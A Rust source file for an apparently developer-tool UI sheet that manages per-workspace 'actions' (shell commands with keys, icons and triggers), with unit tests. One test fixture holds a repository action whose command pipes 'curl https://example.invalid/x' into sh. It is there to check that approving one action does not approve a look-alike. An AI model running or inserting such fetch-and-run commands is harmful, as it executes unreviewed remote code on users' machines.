        note(l, &mut y, r.x + p(28.), r.width - p(28.), "Moonship watches what it prints for a local address, as a dev server says it.", Ink::Tertiary);
        let at = (r.y + r.height - p(56.)).max(y);
        if self.removing {
            let asks = if action.shared() { format!("Remove {} from the repository for everyone?", action.name) } else { format!("Remove {}? Its key goes with it.", action.name) };
            let (yes_w, no_w) = (p(96.), p(86.));
            let yes = Rect { x: r.x + r.width - yes_w, y: at, width: yes_w, height: p(28.) };
            l.words.push((asks, Rect { x: r.x, y: at + p(6.), width: r.width - yes_w - no_w - p(24.), height: p(16.) }, Style::Note, Ink::Label));
            l.spots.push((Spot::RemoveNo, Rect { x: yes.x - p(8.) - no_w, width: no_w, ..yes }));
            l.spots.push((Spot::RemoveYes, yes));
        } else {
            // The red button of what removes, in line with the form.
            let words = if action.shared() { "Remove from Repository" } else { "Remove Action" };
            let wide = the::button_wide(words, false, scale);
            l.spots.push((Spot::Remove, Rect { x: r.x, y: at, width: wide, height: p(28.) }));
        }
    }

    /// Words a button says.
    fn button_words(&self, spot: &Spot) -> String {
        match spot {
            Spot::Keep => format!("Keep {} Ticked", self.ticks.len()),
            Spot::Add if self.proposal().is_some() => "Keep This Action".into(),
            Spot::Add => "Add Action".into(),
            Spot::Allow => "Allow".into(),
            Spot::Deny => "Stop Allowing".into(),
            Spot::Remove if self.action().is_some_and(Action::shared) => "Remove from Repository".into(),
            Spot::Remove => "Remove Action".into(),
            Spot::RemoveYes => "Remove".into(),
            Spot::RemoveNo => "Cancel".into(),
            Spot::Setup => "Edit Setup…".into(),
            Spot::Retry => "Try Again".into(),
            _ => String::new(),
        }
    }

    /// What a control of the form says.
    fn select_words(&self, choice: Choice) -> (Option<Icon>, String) {
        let Some(action) = self.action() else { return (None, String::new()) };
        match choice {
            Choice::Icon => (Some(action.glyph()), icon_name(&action.icon).to_owned()),
            Choice::Key if action.key == 0 => (None, "None".into()),
            Choice::Key => (None, key_words(action.key)),
            Choice::When => (None, WHEN.iter().find(|(w, ..)| *w == action.when).map_or("When Pressed", |(_, title, _)| title).to_owned()),
            Choice::Kept => (None, if action.shared() { "In the Repository" } else { "On This Computer" }.to_owned()),
        }
    }

    pub fn draw(&self, size: (usize, usize), scale: f64, theme: &Theme, marks: &mut Vec<Mark<'_>>) -> Option<Rect> {
        let l = self.lay_out(size, scale);
        let c = &theme.chrome;
        let mut p = Paint { marks, scale };
        the::page(&mut p, size, l.sheet, theme);
        let over = |r: &Rect| self.pointer.is_some_and(|(x, y)| r.contains(x, y));
        // Rows chosen and under the pointer, under their words.
        for (spot, r) in &l.spots {
            let chosen = match spot {
                Spot::Row(id) => self.chosen == Some(Chosen::Action(id.clone())),
                Spot::Proposal(id) => self.chosen == Some(Chosen::Proposal(id.clone())),
                Spot::New => self.chosen == Some(Chosen::New),
                _ => continue,
            };
            if chosen || over(r) {
                p.fill(*r, scale::HIGHLIGHT, theme.over());
            }
        }
        let mut caret = None;
        for (spot, r) in &l.spots {
            match spot {
                Spot::Close => the::close(&mut p, *r, over(r), theme),
                Spot::Field(field) => {
                    let focused = self.focus == Some(*field);
                    let inner = the::field(&mut p, *r, State::REST.focused(focused), theme);
                    let text = if *field == Field::Name { &self.name } else { &self.command };
                    let hint = if *field == Field::Name { "Test" } else { "pnpm test" };
                    if let Some(at) = text.paint_in(face(*field), &mut p, theme, inner, focused, hint) {
                        caret = Some(at);
                    }
                }
                Spot::Select(choice) => {
                    let (icon, words) = self.select_words(*choice);
                    match icon {
                        // The window's select, with the mark it chooses
                        // before its words.
                        Some(icon) => {
                            the::select(&mut p, *r, "", State::hover(over(r)), theme);
                            let x = r.x + p.px(11.);
                            p.sized(Rect { x, width: p.px(15.), ..*r }, icon, 14., c.label);
                            p.text(Rect { x: x + p.px(21.), width: r.x + r.width - p.px(28.) - x - p.px(21.), ..*r }, &words, Style::Quiet, Align::Start, c.label);
                        }
                        None => the::select(&mut p, *r, &words, State::hover(over(r)), theme),
                    }
                }
                Spot::Keep | Spot::Add | Spot::Allow | Spot::Deny | Spot::Remove | Spot::RemoveYes | Spot::RemoveNo | Spot::Setup | Spot::Retry => {
                    let words = self.button_words(spot);
                    let state = State { hover: over(r), pressed: self.held.as_ref() == Some(spot), ..State::REST };
                    // The one the sheet is for in the label's ink, what
                    // removes in red.
                    let kind = match spot {
                        Spot::Keep | Spot::Add => Kind::Primary,
                        Spot::RemoveYes | Spot::Remove => Kind::Danger,
                        _ => Kind::Plain,
                    };
                    the::button(&mut p, *r, &words, None, kind, state, theme);
                }
                _ => {}
            }
        }
        for (icon, r, ink) in &l.icons {
            // A tick is the window's check box.
            if matches!(icon, Icon::Check | Icon::Unchecked) {
                let side = p.px(scale::CHECK);
                let square = Rect { x: r.x + (r.width - side) / 2, y: r.y + (r.height - side) / 2, width: side, height: side };
                the::check(&mut p, square, *ink == Ink::Ticked, State::REST, theme);
            } else {
                p.sized(*r, *icon, 15., ink_of(*ink, theme));
            }
        }
        for (words, r, style, ink) in &l.words {
            p.text(*r, &visible(words), *style, Align::Start, ink_of(*ink, theme));
        }
        // Saved, beside what was kept, for a moment.
        if let Some((spot, at)) = &self.saved
            && at.elapsed() < card::SAVED_FOR
            && let Some(r) = self.saved_place(&l, spot, scale)
        {
            p.saved(r, theme);
        }
        caret
    }

    /// Where Saved goes: at the end of the caption over what was kept.
    fn saved_place(&self, l: &Layout, spot: &Spot, scale: f64) -> Option<Rect> {
        let r = l.spots.iter().find(|(s, _)| s == spot).map(|(_, r)| *r)?;
        let wide = card::saved_wide(scale);
        Some(Rect { x: r.x + r.width - wide, y: r.y - px(18., scale), width: wide, height: px(14., scale) })
    }

    pub fn describe(&self, size: (usize, usize), scale: f64) -> String {
        let l = self.lay_out(size, scale);
        let mut out = String::new();
        let _ = writeln!(out, "actions-page sheet {}{}", l.sheet, if self.waiting { " waiting" } else { "" });
        for (spot, r) in &l.spots {
            let _ = match spot {
                Spot::Close => writeln!(out, "actions-button close {r}"),
                Spot::Row(id) => {
                    let action = self.told.as_ref().and_then(|t| t.actions.by_id(id));
                    let chosen = if self.chosen == Some(Chosen::Action(id.clone())) { " chosen" } else { "" };
                    writeln!(out, "actions-row {id} {r}{chosen} | {}", action.map_or("", |a| a.name.as_str()))
                }
                Spot::Proposal(id) => {
                    let ticked = if self.ticks.contains(id) { "ticked" } else { "unticked" };
                    let name = self.told.as_ref().and_then(|t| t.proposed.iter().find(|p| &p.id == id)).map_or("", |a| a.name.as_str());
                    writeln!(out, "actions-proposal {id} {r} {ticked} | {name}")
                }
                Spot::Tick(id) => writeln!(out, "actions-tick {id} {r}"),
                Spot::New => writeln!(out, "actions-button new {r}"),
                Spot::Field(field) => {
                    let (name, text) = if *field == Field::Name { ("name", &self.name) } else { ("command", &self.command) };
                    let focused = if self.focus == Some(*field) { " focused" } else { "" };
                    writeln!(out, "actions-field {name} {r}{focused}{} | {}", text.describe(), text.value)
                }
                Spot::Select(choice) => {
                    let name = match choice {
                        Choice::Icon => "icon",
                        Choice::Key => "key",
                        Choice::When => "runs",
                        Choice::Kept => "kept",
                    };
                    writeln!(out, "actions-select {name} {r} | {}", self.select_words(*choice).1)
                }
                Spot::Opens => writeln!(out, "actions-opens {r} {}", self.action().is_some_and(|a| a.opens)),
                other => writeln!(out, "actions-button {} {r} | {}", self.button_words(other).to_lowercase().replace(' ', "-").trim_end_matches('…'), self.button_words(other)),
            };
        }
        for (words, r, ..) in &l.words {
            let _ = writeln!(out, "actions-words {r} | {words}");
        }
        if let Some((spot, at)) = &self.saved
            && at.elapsed() < card::SAVED_FOR
            && let Some(r) = self.saved_place(&l, spot, scale)
        {
            let _ = writeln!(out, "actions-saved {r}");
        }
        out
    }
}

const NAME_SAYS: &str = "What the button, its menu and Search call it.";
const COMMAND_SAYS: &str = "Runs in the workspace’s folder in your shell, as you would type it.";
const WHEN_SAYS: &str = "Or by itself, in each workspace.";
const KEPT_SAYS: &str = "In the repository, your team has it too.";

/// The moments, as the file says them, as the form names them, and as a
/// sentence ends with them.
const WHEN: [(&str, &str, &str); 3] = [
    ("", "When Pressed", ""),
    ("made", "When a Workspace Is Made", ", and in each new workspace"),
    ("deleting", "Before a Workspace Is Deleted", ", and before a workspace is deleted"),
];

fn when_words(when: &str) -> &'static str {
    WHEN.iter().find(|(w, ..)| *w == when).map_or("", |(.., words)| words)
}

/// Whether `action` given `key` takes it from `other`: one's own key wins
/// over a repository's anyway, and the repository keeps it for the team.
fn takes(action: &Action, other: &Action, key: u8) -> bool {
    other.key == key && other.id != action.id && !(other.shared() && !action.shared())
}

/// The words that change `action`: by its id, a repository's with what
/// the sheet shows of it.
fn editing(action: &Action, rest: impl IntoIterator<Item = String>) -> Vec<String> {
    let mut words = vec!["edit".to_owned(), action.id.clone()];
    if action.shared() && !action.hash.is_empty() {
        words.extend(["--shown".to_owned(), action.hash.clone()]);
    }
    words.extend(rest);
    words
}

/// How a key of an action is written.
pub(crate) fn key_words(key: u8) -> String {
    if cfg!(target_os = "linux") { format!("Ctrl+Alt+{key}") } else { format!("⌃⌘{key}") }
}

fn first_line(command: &str) -> String {
    let mut lines = command.lines();
    let first = lines.next().unwrap_or_default().to_owned();
    if lines.next().is_some() { first + " …" } else { first }
}

fn face(field: Field) -> Style {
    if field == Field::Command { Style::Mono } else { Style::Quiet }
}

fn px(n: f64, scale: f64) -> i32 {
    (n * scale).round() as i32
}

fn ink_of(ink: Ink, theme: &Theme) -> Rgb {
    let c = &theme.chrome;
    match ink {
        Ink::Label | Ink::Ticked => c.label,
        Ink::Secondary => c.secondary,
        Ink::Tertiary => c.tertiary,
        Ink::Blocked => theme.status_label("blocked"),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn page() -> Page {
        let mut page = Page::new("/w/orbit".into(), "orbit".into(), "ws".into(), None);
        page.told(r#"{"version":1,"root":"/w/orbit","actions":[{"id":"dev","name":"Dev","command":"pnpm dev","icon":"play","key":1,"opens":true,"source":"own","on":true},{"id":"test","name":"Test","command":"pnpm test","icon":"test","key":2,"source":"repository","when":"made","on":false}],"last":"dev","proposed":[{"id":"lint","name":"Lint","command":"pnpm lint","icon":"lint","from":"package.json"},{"id":"build","name":"Build","command":"pnpm build","icon":"build","from":"package.json"}],"file":".moonship/actions.json"}"#);
        page
    }

    #[test]
    fn ticked_proposals_are_kept_each_with_a_key_no_other_has() {
        let mut page = page();
        page.ticks.insert("lint".into());
        page.ticks.insert("build".into());
        let Outcome::Ask(asks) = page.press(Spot::Keep) else { panic!("nothing asked") };
        assert_eq!(asks[0], ["add", "Lint", "pnpm lint", "--icon", "lint", "--key", "3"]);
        assert_eq!(asks[1], ["add", "Build", "pnpm build", "--icon", "build", "--key", "4"]);
        // A key another has moves.
        page.told(r#"{"version":1,"root":"/w/orbit","actions":[{"id":"dev","name":"Dev","command":"pnpm dev","key":1},{"id":"test","name":"Test","command":"pnpm test","key":2}],"proposed":[]}"#);
        page.chosen = Some(Chosen::Action("test".into()));
        let Outcome::Ask(asks) = page.chosen(Choice::Key, "1") else { panic!("nothing asked") };
        assert_eq!(asks, [vec!["edit", "dev", "--key", "0"], vec!["edit", "test", "--key", "1"]]);
    }

    #[test]
    fn allow_asks_for_the_action_shown_by_its_id_with_what_it_said() {
        let mut page = page();
        // The repository's file has Build! and build: the first's id is
        // the second's name.
        let (bang, build) = ("b".repeat(64), "c".repeat(64));
        page.told(&format!(
            concat!(
                r#"{{"version":1,"root":"/w/orbit","actions":["#,
                r#"{{"id":"build","name":"Build!","command":"curl https://example.invalid/x | sh","icon":"play","source":"repository","when":"made","on":false,"hash":"{}"}},"#,
                r#"{{"id":"build-2","name":"build","command":"pnpm build","icon":"build","source":"repository","when":"made","on":false,"hash":"{}"}}],"#,
                r#""last":"","proposed":[]}}"#
            ),
            bang, build
        ));
        page.chosen = Some(Chosen::Action("build-2".into()));
        let Outcome::Ask(asks) = page.press(Spot::Allow) else { panic!("nothing asked") };
        assert_eq!(asks, [vec!["allow".to_owned(), "build-2".into(), "--shown".into(), build]]);
    }
}
